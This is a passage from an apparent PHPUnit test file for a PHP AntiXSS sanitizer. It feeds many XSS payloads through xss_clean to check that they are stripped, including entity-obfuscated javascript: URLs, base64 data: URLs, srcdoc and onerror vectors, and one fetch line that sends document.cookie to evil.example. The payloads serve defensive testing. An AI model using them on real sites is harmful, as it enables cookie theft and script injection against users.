        foreach ($testArray as $str => $isXss) {
            $info = 'testing: ' . \substr($str, 0, 12) . '... (' . \strlen($str) . ' bytes)';

            $antiXss = new AntiXSS();
            $output = $antiXss->xss_clean($str);
            static::assertSame($isXss, $antiXss->isXssFound(), $info);
            if ($isXss === false) {
                static::assertSame($str, $output, $info);
            }

            $result = $this->cleanInSeparateProcessWithoutCoverage($str);
            static::assertSame($output, $result['output'], $info);
            static::assertLessThan(5.0, $result['duration'], $info);
        }

        // the result is the same as before: a call in front of the last ")" is encoded, the rest is kept
        $testArray = [
            'eval(1) alert(2) eval('              => 'eval&#40;1&#41; alert&#40;2&#41; eval(',
            'x eval (1) y) system (Linux) alert(' => 'x eval &#40;1&#41; y) system (Linux) alert(',
            'foo(eval(bar(1)) baz('               => 'foo(eval&#40;bar(1&#41;) baz(',
            'eval(alert(1) prompt('               => 'eval&#40;alert(1&#41; prompt(',
            'alert(1'                             => 'alert(1',
            ') eval(1'                            => ') eval(1',
        ];

        foreach ($testArray as $before => $after) {
            static::assertSame($after, (new AntiXSS())->xss_clean($before), 'testing: ' . $before);
        }
    }

    public function testManyDifferentAttributesInOneTag()
    {
        // the quoted attributes of a tag were collected with one "preg_match()" + "str_replace()" + "substr_count()"
        // over the rest of the tag per attribute (quadratic runtime): took ~10 - 25 seconds per tag before the fix
        // and a few milliseconds afterwards, so the time limit is very generous on purpose (CI runs with Xdebug)
        $attributes = '';
        for ($i = 0; $i < 30000; ++$i) {
            $attributes .= ' a' . $i . '=""';
        }

        // "<a>" + "<img>": "_filter_attributes()" + "_decode_entity()" | "<p>": only "_decode_entity()"
        foreach (['a', 'img', 'p'] as $tag) {
            $str = '<' . $tag . $attributes . '>';
            $antiXss = new AntiXSS();

            $start = \microtime(true);
            $result = $antiXss->xss_clean($str);
            $duration = \microtime(true) - $start;

            static::assertSame($str, $result, 'testing: <' . $tag . '>');
            static::assertFalse($antiXss->isXssFound(), 'testing: <' . $tag . '>');
            static::assertLessThan(5.0, $duration, 'testing: <' . $tag . '>');
        }
    }

    public function testHarmlessAttributesWithoutQuotesAreKept()
    {
        foreach (
            [
                '<a href=https://example.com/>x</a>',
                '<a href=//example.com/a%20b.html>x</a>',
                '<a href=/a?b=1&c=2#d>x</a>',
                '<a href=/a?b=1&amp;c=2>x</a>',
                '<a href=mailto:foo@example.com>x</a>',
                '<a href=tel:+49-123>x</a>',
                '<a href=#top class=btn>x</a>',
                '<a href=/ü/é.html>x</a>',
                '<a class=btn href="/x" id="a" name="b">x</a>',
                '<a href="/x" target="_blank" rel=noopener>x</a>',
                '<a href="/a.pdf" download>x</a>',
                '<a href="/x" >x</a>',
                "<a  href='/x'  title=\"a\"\n>x</a>",
                '<a href= form/help>x</a>',
                "<a\n  href=/x\n  class='b'\n>x</a>",
                '<A HREF = /x>x</A>',
                '<img src=a.png alt=b>',
                '<img src="a.png" width=96 height=64>',
                '<img src="a.png" width=96 height=64 />',
                '<img src=a.png ismap alt="">',
            ] as $html
        ) {
            $antiXss = new AntiXSS();
            static::assertSame($html, $antiXss->xss_clean($html));
            static::assertFalse($antiXss->isXssFound(), $html);
        }

        // ... also if these tags are allowed
        $antiXss = new AntiXSS();
        $antiXss->removeEvilHtmlTags(['video', 'audio', 'source']);
        $html = '<video src=a.mp4 controls width=100><source src=b.mp4 type=video/mp4></video><audio src=a.mp3 loop></audio>';
        static::assertSame($html, $antiXss->xss_clean($html));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testAttributesWithoutQuotesAreRemovedIfOneIsNotHarmless()
    {
        foreach (
            [
                // no event handler
                '<a href=/x onclick=alert(1)>x</a>'               => '<a >x</a>',
                '<a class=b onfoo=x>x</a>'                        => '<a >x</a>',
                // no other scheme, also not encoded or in another attribute
                '<a class=b href=javascript:alert(1)>x</a>'       => '<a >x</a>',
                '<a class=b href=java&#115;cript&colon;alert(1)>' => '<a >',
                '<a class=b href=data:text/html,x>x</a>'          => '<a >x</a>',
                '<a class=b title=a:b>x</a>'                      => '<a >x</a>',
                // the quoted values are checked like before
                '<a class=b href="javascript:alert(1)">x</a>'     => '<a class=b href="">x</a>',
                '<a class=b href="data:text/html,x">x</a>'        => '<a class=b href="">x</a>',
                "<a class=b\nhref=\"data:text/html,x\">x</a>"     => "<a class=b\nhref=\"\">x</a>",
                // the names of elements can replace the properties of the document
                '<img src=a.png name=body>'                       => '<img >',
                '<img src=a.png id=body>'                         => '<img >',
                // no quotes, brackets, ";" ... in the value, and no other chars in the name
                '<a class=b title=a"b>x</a>'                      => '<a >x</a>',
                '<a class=b title=a`b>x</a>'                      => '<a >x</a>',
                '<a class=b title=a(1)>x</a>'                     => '<a >x</a>',
                '<a class=b title=a;b>x</a>'                      => '<a >x</a>',
                '<a class=b href=/x a:b>x</a>'                    => '<a >x</a>',
            ] as $html => $expected
        ) {
            $antiXss = new AntiXSS();
            static::assertSame($expected, $antiXss->xss_clean($html), $html);
            static::assertTrue($antiXss->isXssFound(), $html);
        }
    }

    public function testAddedEvilAttributesWithoutValueAreRemoved()
    {
        foreach (
            [
                '<a href="/a.pdf" download>x</a>'          => '<a href="/a.pdf" >x</a>',
                '<a href=/a.pdf DOWNLOAD title=b>x</a>'    => '<a href=/a.pdf  title=b>x</a>',
                "<a download\nhref='/a.pdf'>x</a>"         => "<a \nhref='/a.pdf'>x</a>",
                '<img src="a.png" data-foo-1 />'           => '<img src="a.png"  />',
                '<img src=a.png data-foo-1/>'              => '<img src=a.png />',
                '<p download>x</p>'                        => '<p >x</p>',
                '<p title="a > b" download data-bar-2>'    => '<p title="a > b"  >',
                '<p download="1" download a=\'"\' download>' => '<p   a=\'"\' >',
            ] as $html => $expected
        ) {
            $antiXss = new AntiXSS();
            $antiXss->addEvilAttributes(['download', '(?:data-(foo|bar)-\\d+)']);
            static::assertSame($expected, $antiXss->xss_clean($html));
            static::assertTrue($antiXss->isXssFound(), $html);
        }

        // ... also from many tags and in the fallback for too many attributes, but the text is kept
        foreach (['<p download>', '<p download="x">', '<p download download=1>'] as $tag) {
            $antiXss = new AntiXSS();
            $antiXss->addEvilAttributes(['download']);
            static::assertSame(
                \str_repeat($tag === '<p download download=1>' ? '<p  >' : '<p >', 10002) . '<p >x</p><a href="/download/a.pdf">a download of b</a>',
                $antiXss->xss_clean(\str_repeat($tag, 10002) . '<p download>x</p><a href="/download/a.pdf">a download of b</a>'),
                $tag
            );
        }
        // ... and in the fallback for too many starts of a tag in a value
        $antiXss = new AntiXSS();
        $antiXss->addEvilAttributes(['download']);
        static::assertFalse(\stripos($antiXss->xss_clean('<p x=' . \str_repeat('<b/y=', 2000) . ' download>'), 'download'));

        // ... but the same word in a value, in another name or in a text is kept
        foreach (
            [
                '<a href=/a.pdf title="a download of the form" class=download>x</a>',
                '<a href= download/a.pdf title= download>x</a>',
                '<p title="a download" class= download data-download>x</p>',
                'The download is < 1 MB, the download-speed is > 1 MB',
            ] as $html
        ) {
            $antiXss = new AntiXSS();
            $antiXss->addEvilAttributes(['download']);
            static::assertSame($html, $antiXss->xss_clean($html));
            static::assertFalse($antiXss->isXssFound(), $html);
        }

        // ... and the default ones do nothing without a value, so they are kept
        $html = '<a  href= form/a  download style >x</a><p style download>y</p>';
        $antiXss = new AntiXSS();
        static::assertSame($html, $antiXss->xss_clean($html));
        $antiXss->addEvilAttributes(['download', 'style'])->removeEvilAttributes(['download', 'style']);
        static::assertSame($html, $antiXss->xss_clean($html));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testLinkIsCheckedBehindEverySeparator()
    {
        foreach ([' ', "\t", "\n", "\r", "\f", "\r\n", '/', ' / ', ''] as $separator) {
            foreach (['a' => 'href', 'img' => 'src'] as $tag => $attribute) {
                $html = '<' . $tag . ' title="b"' . $separator . $attribute . '="data:text/html,x">';
                $antiXss = new AntiXSS();
                static::assertFalse(\strpos($antiXss->xss_clean($html), 'data:'), $html);
                static::assertTrue($antiXss->isXssFound(), $html);
            }
        }

        // ... also with whitespace in front of the "=" and if the end of another name looks like a link
        foreach (['%s ="data:x"', "%s\n= 'data:x'", 'data-%s="/x" %s="data:x"', "data-%s=/x\n%s = \"data:x\"", 'x%s="" %s="data:x"'] as $attributes) {
            foreach (['a' => 'href', 'img' => 'src'] as $tag => $attribute) {
                $html = '<' . $tag . ' ' . \str_replace('%s', $attribute, $attributes) . '>';
                $antiXss = new AntiXSS();
                static::assertFalse(\strpos($antiXss->xss_clean($html), 'data:'), $html);
                static::assertTrue($antiXss->isXssFound(), $html);
            }
        }

        // ... also with encoded chars like in the browser, and behind a text that looks like the end of the tag
        foreach (
            [
                '%s="data&colon;text/html,x"',
                '%s="data&#58text/html,x"',
                '%s=\'&#100;at&#x61:text/html,x\'',
                '%s="&#1;&NewLine; D&#065;&Tab;TA&#x3A;text/html,x"',
                'title="> %s=\'/\'" %s="data:text/html,x"',
                'title=\'1 > 0 %s="/\' %s="data:text/html,x"',
            ] as $template
        ) {
            foreach (['a' => 'href', 'img' => 'src'] as $tag => $attribute) {
                $attributes = \str_replace('%s', $attribute, $template);
                $antiXss = new AntiXSS();
                static::assertSame(
                    '<' . $tag . ' ' . \preg_replace('/^(.*' . $attribute . '=).*$/s', '$1""', $attributes) . '>',
                    $antiXss->xss_clean('<' . $tag . ' ' . $attributes . '>'),
                    $attributes
                );
                static::assertTrue($antiXss->isXssFound(), $attributes);
            }
        }

        // ... but an image is kept
        foreach (
            [
                '<img src="data&#x3A;image&#x2F;png&#x3B;base64,iVBORw0KGgo&#x3D;" alt="x">',
                '<img src="da&Tab;ta&colon;image/png;&#10;base64,iVBORw0KGgo&#x3D;" alt="x">',
                // ... and this is no ":"
                '<a href="data&#580;x">x</a>',
                '<a href="data&#x3ab;x">x</a>',
            ] as $html
        ) {
            static::assertSame($html, (new AntiXSS())->xss_clean($html));
        }

        // text that looks like a link is kept
        foreach (
            [
                '<a title="see /href=x and \'href=y\'" href="/x">y</a>',
                '<a data-href="see window.foo and \'href=y\'">y</a>',
                '<a data-href="see window.foo and href=y" href="/x">y</a>',
                '<img data-src="see window.foo and src=y" src="/x">',
            ] as $html
        ) {
            $antiXss = new AntiXSS();
            static::assertSame($html, $antiXss->xss_clean($html));
            static::assertFalse($antiXss->isXssFound(), $html);
        }
    }

    public function testLongTagWithManyLinkAttributesIsNotQuadratic()
    {
        foreach (['a' => 'href', 'img' => 'src'] as $tag => $attribute) {
            $html = '<' . $tag . \str_repeat(' ' . $attribute . '=x', 55000) . '>';

            $start = \microtime(true);
            $output = (new AntiXSS())->xss_clean($html);
            static::assertLessThan(5.0, \microtime(true) - $start, $tag);

            // old PCRE versions can not check such a long tag: then all attributes are removed
            static::assertTrue($output === $html || $output === '<' . $tag . ' >', $tag);
        }
    }

    public function testAttributesAreFoundInOnePass()
    {
        // harmless: an attribute was also removed from the rest of the tag (and reported as XSS)
        $testArray = [
            '<a href="x" data-href="x">y</a>',
            '<img src="a.png" alt="a.png" data-src="a.png">',
            '<img src="a.png" alt=\'the src="a.png" attribute\'>',
            '<a title="y" title="y">z</a>',
            '<a href="x" y=z title="y">z</a>',
            '<a href="x" title="y" title="y">z</a>',
            '<img src="a.png" alt="a" alt="a" alt="a">',
            // ... and the rest was glued together to a new attribute (here: "href")
            '<a a="b" hra="b"ef="//example.com/">z</a>',
        ];

        foreach ($testArray as $str) {
            $antiXss = new AntiXSS();
            static::assertSame($str, $antiXss->xss_clean($str), 'testing: ' . $str);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $str);
        }

        $testArray = [
            // only the quoted attributes are kept, if one attribute is not harmless (a repeated one is returned once)
            '<a href="x" y=; title="y" >z</a>'                                                       => '<a href="x" title="y">z</a>',
            '<a href="x" title="y" title="y" y=;>z</a>'                                              => '<a href="x" title="y">z</a>',
            '<img src="a.png" alt="a" alt="a" alt="a" y=;>'                                          => '<img src="a.png" alt="a">',
            '<a x a="b"="c">z</a>'                                                                   => '<a  a="b">z</a>',
            // XSS in a repeated attribute or next to another attribute is still removed
            '<a href="javascript:alert(1)" href="javascript:alert(1)">z</a>'                         => '<a href="" href="">z</a>',
            '<a a="b" hra="b"ef="&#106;avascript:alert(1)">z</a>'                                    => '<a a="b" hra="b"ef="(1)">z</a>',
            '<p title="&#106;avascript:alert(1)" data-title="&#106;avascript:alert(1)">y</p>'        => '<p title="(1)" data-title="(1)">y</p>',
            '<p title="x" data-x="&#106;avascript:alert(1)" data-x="&#106;avascript:alert(1)">y</p>' => '<p title="x" data-x="(1)" data-x="(1)">y</p>',
            // ... also in a value that contains another attribute (the encoded "javascript:" was kept)
            '<area title="x" href=\'&#106;avascript:alert(1)//title="x"y\'>'                         => '<area title="x" href=\'\'>',
        ];

        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);
        }
    }

    public function testDataUriAndSrcJsRegexDoNotRescanFromEveryPrefix()
    {
        // every "data:" / 'src="' was the start of a new scan to the end of the string (and from every "base64" in it)
        $inputs = [
            \str_repeat('"data:', 5000) . \str_repeat('base64', 300) . \str_repeat('a', 2000),
            \str_repeat('src="', 30000) . '<!--x-->',
            'src="a.js"' . \str_repeat("src='", 30000) . '<!--x-->',
        ];
        foreach ($inputs as $input) {
            $start = \microtime(true);
            (new AntiXSS())->xss_clean($input);
            static::assertLessThan(5.0, \microtime(true) - $start, 'testing: ' . \substr($input, 0, 20) . ' ...');
        }

        // the same results as before, also after an unfinished "data:" / 'src="' and for the other regexes / wrappers
        $testArray = [
            '<a href="data:text/html;base64,PHNjcmlwdD4=">x</a>'                    => '<a href="">x</a>',
            "da\tta:text/html;base64,AAAA tail"                                     => 'AAAA tail',
            'data:image/svg+xml;base64,AAAA'                                        => 'AAAA',
            'x data:a data:b;base64,CC, data:image/gif;base64,R0lG data:c;base64,D' => 'x CC, data:image/gif;base64,R0lG D',
            'data:x window.location y'                                              => 'data:x  y',
            'src="a.js" and src="b" and src="c.js" tail'                            => ' tail',
            'src="a src=\'b.js\' c'                                                 => 'src="a  c',
            'src=|a.js| b'                                                          => ' b',
            'src="x document.location y'                                            => 'src="x  y',
        ];
        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);
        }

        // harmless: no "base64" + "," / no '.js"' after the prefix
        foreach (['data:image/png;base64,AAAA', '"data: is plural, base64 is an encoding', 'src="a" and .js'] as $harmless) {
            $antiXss = new AntiXSS();
            static::assertSame($harmless, $antiXss->xss_clean($harmless));
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $harmless);
        }

        // a backtracking verb in a custom regex does not end the search for the built-in regexes
        $antiXss = new AntiXSS();
        $antiXss->addNeverAllowedRegex(['foo(*COMMIT)bar' => '']);
        static::assertSame('foo x  y', $antiXss->xss_clean('foo x document.location y'));
        static::assertSame('x  y', $antiXss->xss_clean('x foobar y'));
    }

    public function testUtf7CallbackFailsClosedIfPcreFails()
    {
        $antiXss = new AntiXSS();

        // "+ADw-" is "<" in UTF-7, and a sequence that is not decodable (invalid UTF-8) is removed
        static::assertSame('<', $this->invokeMethod($antiXss, '_repack_utf7_callback', [['+ADw-', 'ADw']]));
        static::assertSame('', $this->invokeMethod($antiXss, '_repack_utf7_callback', [['+wyg-', 'wyg']]));
        static::assertNotTrue($antiXss->isXssFound());

        $originalBacktrackLimit = \ini_get('pcre.backtrack_limit');

        try {
            \ini_set('pcre.backtrack_limit', '1');

            $output = $this->invokeMethod($antiXss, '_repack_utf7_callback', [['+ADw-', 'ADw']]);
        } finally {
            if ($originalBacktrackLimit !== false) {
                \ini_set('pcre.backtrack_limit', (string) $originalBacktrackLimit);
            }
        }

        // the sequence must not disappear unchecked: no "+" (= no UTF-7 shift sequence) and reported as XSS
        static::assertSame('ADw-', $output);
        static::assertTrue($antiXss->isXssFound());
    }

    public function testEncodedCallStringNextToHtmlTagsIsRemoved()
    {
        // text next to html-tags is not entity-decoded before the filters run, but the browser decodes every char of
        // a URL scheme (not only the ":") in an attribute value and removes tabs and newlines from the URL
        $antiXss = new AntiXSS();
        static::assertSame(
            '<a  x="y"href="">click</a><b>y</b>',
            $antiXss->xss_clean('<a \' x="y"href="j&#97;vascript:print()">click</a><b>y</b>')
        );
        static::assertTrue($antiXss->isXssFound());

        $antiXss = new AntiXSS();
        static::assertSame(
            '<a  x="y"href="">click</a><b>y</b>',
            $antiXss->xss_clean('<a \' x="y"href="java&Tab;script:print()">click</a><b>y</b>')
        );
        static::assertTrue($antiXss->isXssFound());

        $schemes = [
            'j&#97;vascript:',
            'j&#097vascript:',
            'j&#x61;vascript:',
            'j&#X061vascript:',
            '&#74;AVASCR&#x49;PT:',
            '&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;',
            'java&Tab;script:',
            'java&NewLine;script:',
            'java&#9;script:',
            'java&#x0A;script:',
            'java&#13;script:',
            "java&Tab;\nscript:",
            'javascript&Tab;:',
            'j&#97;va&#xD;script&#10;&colon;',
            'v&#98;script:',
        ];
        $templates = [
            // the single "'" has no partner, so this is no html-tag for "_decode_string()", but for the browser
            '<a \' x="y"href="%sprint()">click</a><b>y</b>',
            '<area \' shape=default href="%sprint()"><b>y</b>',
            // e.g. printed into <a href="OUT">
            '<b>x</b>%sprint()//',
        ];
        foreach ($schemes as $scheme) {
            foreach ($templates as $template) {
                $input = \sprintf($template, $scheme);
                $antiXss = new AntiXSS();
                $output = $antiXss->xss_clean($input);
                static::assertTrue($antiXss->isXssFound(), 'testing: ' . $input);
                static::assertFalse(\stripos($output, 'script'), 'testing: ' . $input . ' | ' . $output);
                static::assertFalse(\stripos($output, 'print'), 'testing: ' . $input . ' | ' . $output);
            }
        }

        // also for strings from "addNeverAllowedCallStrings()"
        $antiXss = new AntiXSS();
        $antiXss->addNeverAllowedCallStrings(['fake-scheme']);
        static::assertSame('<b>x</b>()//', $antiXss->xss_clean('<b>x</b>f&#65;ke&#45;sch&Tab;eme&#58;print()//'));
        static::assertTrue($antiXss->isXssFound());

        // no never allowed URL scheme for the browser
        $testArray = [
            '<b>Tom &amp; Jerry</b>: it&#39;s a &#34;javascript&#34; book',
            '<b>x</b> caf&#233; &#8211; menu: coffee&#9;tea',
            '<b>x</b> &Tab;indent&NewLine;next: line',
            '<b>x</b> x&#106;avascript:print()',
            '<b>x</b> j&#228;vascript:print()',
            '<b>x</b> j&#x6aavascript:print()',
            '<b>x</b> j&#970;vascript:print()',
        ];
        foreach ($testArray as $input) {
            $antiXss = new AntiXSS();
            static::assertSame($input, $antiXss->xss_clean($input));
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $input);
        }
    }

    public function testXhtmlEvilTagsWithNonAsciiNamespacePrefix()
    {
        // name chars for the XML parser of an XHTML page, which are replaced by a space (U+1680, U+FFA0), removed
        // (U+200C, U+FFFD, invalid UTF-8) or no letters / numbers (U+00B7, U+0301, U+180E) in the checked string
        $prefixes = ["x\u{1680}", "x\u{FFA0}", "\u{1680}", "\u{200C}", "\u{FFFD}", "\xFF", "x\u{B7}", "x\u{0301}", "x\u{180E}"];
        foreach ($prefixes as $prefix) {
            foreach (['script', 'iframe', 'style'] as $tag) {
                $html = '<' . $prefix . ':' . $tag . ' xmlns:' . $prefix . '="http://www.w3.org/1999/xhtml">x</' . $prefix . ':' . $tag . '>';
                $antiXss = new AntiXSS();
                static::assertFalse(\strpos($antiXss->xss_clean($html), '<'), 'testing: ' . $html);
                static::assertTrue($antiXss->isXssFound(), 'testing: ' . $html);
            }

            // no false-positive for harmless prefixed tags
            foreach (['p', 'scripts', 'Style'] as $tag) {
                $html = '<' . $prefix . ':' . $tag . '>ok</' . $prefix . ':' . $tag . '>';
                $antiXss = new AntiXSS();
                static::assertSame($html, $antiXss->xss_clean($html), 'testing: ' . $html);
                static::assertFalse($antiXss->isXssFound(), 'testing: ' . $html);
            }
        }

        // ... and they are kept as they are next to an evil tag
        $antiXss = new AntiXSS();
        static::assertSame('<é·:scripts>ok</é·:scripts>', $antiXss->xss_clean('<é·:scripts>ok</é·:scripts><é·:script>x</é·:script>'));
        static::assertTrue($antiXss->isXssFound());

        // no XML name (it starts with a number), so the text is kept
        $antiXss = new AntiXSS();
        static::assertSame('Temperatur &lt;30°:style A, sonst B', $antiXss->xss_clean('Temperatur <30°:style A, sonst B'));
    }

    public function testNumericCharacterReferenceWithoutSemicolonBeforeRemovedBytes()
    {
        // a byte that is removed from the checked string must not extend the reference in front of it:
        // "&#58\xE91" is ":é1" on a page in e.g. windows-1252 ("\xE9" is invalid UTF-8 here), and not "&#581"
        //
        // INFO: "\v" / "\f" (whitespace in JavaScript) are removed by the same step, if "mbstring" is not installed
        foreach (["\xE9", "\xFF", "\xC3", "\xEF\xBF\xBD", "\v", "\f"] as $removed) {
            foreach (['&#58' . $removed . '1', '&#0058' . $removed . '1', '&#x3a' . $removed . 'a', '&#X3A' . $removed . 'A'] as $colon) {
                $testArray = [
                    '<a href="&#106;avascript' . $colon . '=alert`1`">x</a>' => '<a href="">x</a>',
                    '<area href=&#106;avascript' . $colon . '=alert`1`>'     => '<area href=>',
                    '&#106;avascript' . $colon . '=alert`1`'                 => '',
                ];

                foreach ($testArray as $before => $after) {
                    $antiXss = new AntiXSS();
                    static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . \bin2hex($before));
                    static::assertTrue($antiXss->isXssFound(), 'testing: ' . \bin2hex($before));
                }
            }
        }

        // harmless references in front of such a byte are still returned unchanged
        $antiXss = new AntiXSS();
        $harmless = "<a href=\"/caf&#233\xE91\">caf\xE9 &#58\xE91</a>";
        static::assertSame($harmless, $antiXss->xss_clean($harmless));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testDataUrlWithBase64SplitByTabOrNewlineInFrontOfASpace()
    {
        // browsers remove tabs and newlines in URLs and ignore the space in front of the ",",
        // so 'data:text/html;ba\tse64 ,...' is loaded as a base64 document (e.g. as "src" of an iframe)
        $base64 = 'PHNjcmlwdD5mZXRjaCgxKTwvc2NyaXB0Pg=='; // <script>fetch(1)</script>

        $testArray = [
            "data:text/html;ba\tse64 ," . $base64                                 => $base64,
            "data:text/html;ba\tse64," . $base64                                  => $base64,
            "data:text/html;b\na\ns\ne\n6\n4 ," . $base64                         => $base64,
            "data:text/html;base6\r4  ," . $base64                                => $base64,
            "DATA:text/html;charset=utf-8;BA\tSE64 ," . $base64                   => $base64,
            'data:text/html;ba&Tab;se64 ,' . $base64                              => $base64,
            'data:text/html;bas&#10;e64 ,' . $base64                              => $base64,
            "data:image/svg+xml;ba\nse64 ," . $base64                             => $base64,
            // a "href" / "src" with XSS in it is emptied
            "<area href=\"data:text/html;ba\tse64 ," . $base64 . '">'              => '<area href="">',
            "<iframe src=\"data:text/html;ba\tse64 ," . $base64 . '"></iframe>'    => '&lt;iframe src=""&gt;&lt;/iframe&gt;',
        ];

        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . \rawurlencode($before));
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . \rawurlencode($before));
        }

        // images (other than svg) are still allowed
        foreach (
            [
                'data:image/png;base64 ,iVBORw0KGgo=',
                "data:image/png;ba\tse64 ,iVBORw0KGgo=",
                '<img src="data:image/png;base64 ,iVBORw0KGgo=">',
            ] as $harmless
        ) {
            $antiXss = new AntiXSS();
            static::assertSame($harmless, $antiXss->xss_clean($harmless), 'testing: ' . \rawurlencode($harmless));
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . \rawurlencode($harmless));
        }
    }

    public function testSrcdocAttributeIsRemovedAlsoWithoutHtmlTag()
    {
        // printed into an attribute of an iframe (e.g. '<iframe src="...">'), the quote ends that attribute and
        // "srcdoc" is a document in the origin of the page, in which the browser decodes the escaped markup again
        $testArray = [
            '<b>" srcdoc="&lt;img src=x onerror&#61;fetch(1)&gt;'                   => '<b>" ',
            '<b>" srcdoc="&lt;svg onload&#x3d;fetch(1)&gt;'                         => '<b>" ',
            '<b>" srcdoc="&lt;img src=x on&#101;rror=fetch(1)&gt;'                  => '<b>" ',
            '<b>" srcdoc="&lt;scr&#105;pt&gt;fetch(1)&lt;/scr&#105;pt&gt;'          => '<b>" ',
            '<b>"srcdoc="&lt;img src=x onerror&#61;fetch(1)&gt;'                    => '<b>"',
            '<b>"/srcdoc="&lt;img src=x onerror&#61;fetch(1)&gt;'                   => '<b>"/',
            '<b>\' SRCDOC = \'&lt;svg onload&#x3d;fetch(1)&gt;'                     => '<b>\' ',
            "<b>\"\tsrcdoc\n=\n\"&lt;img src=x onerror&#61;fetch(1)&gt;\" title=\"" => "<b>\"\t title=\"",
            'x srcdoc=&lt;scr&#105;pt&gt;fetch(1)&lt;/scr&#105;pt&gt; <b>'          => 'x  <b>',
            'srcdoc="&lt;img src=x onerror&#61;fetch(1)&gt;" <b>'                   => ' <b>',
            // a "srcdoc" without a value in front of the removed attribute must not get the value after it
            '<b>" srcdoc srcdoc="x" ="&lt;img src=x onerror&#61;fetch(1)&gt;'       => '<b>"  ="&lt;img src=x onerror&#61;fetch(1)&gt;',
            // inside of a html-tag, also after a ">" in a quoted attribute value
            '<b title="1" srcdoc=&lt;img/src/onerror&#61;fetch(1)&gt; >x</b>'       => '<b title="1"  >x</b>',
            '<b title=">" srcdoc="&lt;img src=x onerror&#61;fetch(1)&gt;">x</b>'    => '<b title=">" >x</b>',
            '<iframe srcdoc=x></iframe>Hello world'                                 => '&lt;iframe &gt;&lt;/iframe&gt;Hello world',
        ];

        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);
        }

        // an allowed iframe loses the attribute, too
        $antiXss = new AntiXSS();
        $antiXss->removeEvilHtmlTags(['iframe']);
        static::assertSame('<iframe ></iframe>', $antiXss->xss_clean('<iframe srcdoc=&lt;img/src/onerror&#61;fetch(1)&gt;></iframe>'));
        static::assertTrue($antiXss->isXssFound());

        // no false-positive for "srcdoc" without a value, or where no attribute name can start
        $harmless = [
            'see the srcdoc attribute <b>x</b>',
            '<b>srcdoc</b> = "x"',
            '<p>a=srcdoc=b</p>',
            '<p>https://example.com/?a=1&srcdoc=2</p>',
        ];

        foreach ($harmless as $str) {
            $antiXss = new AntiXSS();
            static::assertSame($str, $antiXss->xss_clean($str), 'testing: ' . $str);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $str);
        }

        // "srcdoc" is an evil attribute, so it can be allowed again
        $antiXss = new AntiXSS();
        $antiXss->removeEvilAttributes(['srcdoc']);
        static::assertSame('<b>" srcdoc="x', $antiXss->xss_clean('<b>" srcdoc="x'));
        static::assertFalse($antiXss->isXssFound());
    }

    /**
     * A html-tag that is still open at the end of a cleaned value takes the next value of the page as its attributes,
     * e.g. '<h1>' . $first . ' ' . $last . '</h1>' was one link with a "javascript:" href for the two values below.
     */
    public function testHtmlTagThatIsStillOpenAtTheEndIsEncoded()
    {
        $antiXss = new AntiXSS();
        $profile = $antiXss->xss_clean([
            'first' => '<a &gt;',
            'last'  => 'href=&#106;avascript:fetch(`//evil.example/?c=`+document[`cookie`])>Alice</a> <i></i>',
        ]);
        static::assertSame('&lt;a &gt;', $profile['first']);
        static::assertTrue($antiXss->isXssFound());

        $testArray = [
            // "&gt;", "%3E" or "+AD4-" is only a ">" in the decoded string, the browser does not close the tag there
            '<a &gt;'            => '&lt;a &gt;',
            '<a %3E'             => '&lt;a %3E',
            '<a &#62;'           => '&lt;a &#62;',
            '<a +AD4-'           => '&lt;a +AD4-',
            '<b a=&gt;'          => '&lt;b a=&gt;',
            '<b a=x/&gt;'        => '&lt;b a=x/&gt;',
            '<b a = &gt;'        => '&lt;b a = &gt;',
            '<B/&gt;'            => '&lt;B/&gt;',
            '</a &gt;'           => '&lt;/a &gt;',
            '<a &gt; title=\''   => '&lt;a &gt; title=\'',
            '<i>x</i> <a &gt; y' => '<i>x</i> &lt;a &gt; y',
            // a ">" inside of a quoted attribute value, that is never closed, does not close the tag
            '<b title=">'                   => '&lt;b title=">',
            '<b title=\'>'                  => '&lt;b title=\'>',
            '</b title=">'                  => '&lt;/b title=">',
            "<b title\n=\n'>"               => "&lt;b title\n=\n'>",
            '<b/title=">'                   => '&lt;b/title=">',
            '<b id="a"title=">'             => '&lt;b id="a"title=">',
            '<b id=\'>\' title=">'          => '&lt;b id=\'>\' title=">',
            '<area shape=default title=\'>' => '&lt;area shape=default title=\'>',
            '<![if a="]><b title=">'        => '<![if a="]>&lt;b title=">',
            // only the open tags are encoded: "<b>" and "</b>" have a ">", the two other tags have none
            '<i>foo</i><p id="a" title=\'>foo <b>bar</b>' => '<i>foo</i>&lt;p id="a" title=\'>foo <b>bar</b>',
            '<b title=\'><i title=">'                     => '&lt;b title=\'>&lt;i title=">',
            // what a "<" means depends on the markup in front of it (e.g. the content of "<xmp>" is text, so that its
            // quote does not open a value), also in front of this string: every possible tag is checked
            '<xmp><i id=\'></xmp><b &gt; title=\'>'       => '<xmp><i id=\'></xmp>&lt;b &gt; title=\'>',
            '<i id=\'></xmp><b &gt; title=\'>'            => '<i id=\'></xmp>&lt;b &gt; title=\'>',
            '<noembed><i id="></noembed><b &gt; title=">' => '<noembed><i id="></noembed>&lt;b &gt; title=">',
            '<b title=\'><i title=">\'>'                  => '<b title=\'>&lt;i title=">\'>',
        ];

        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();

            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
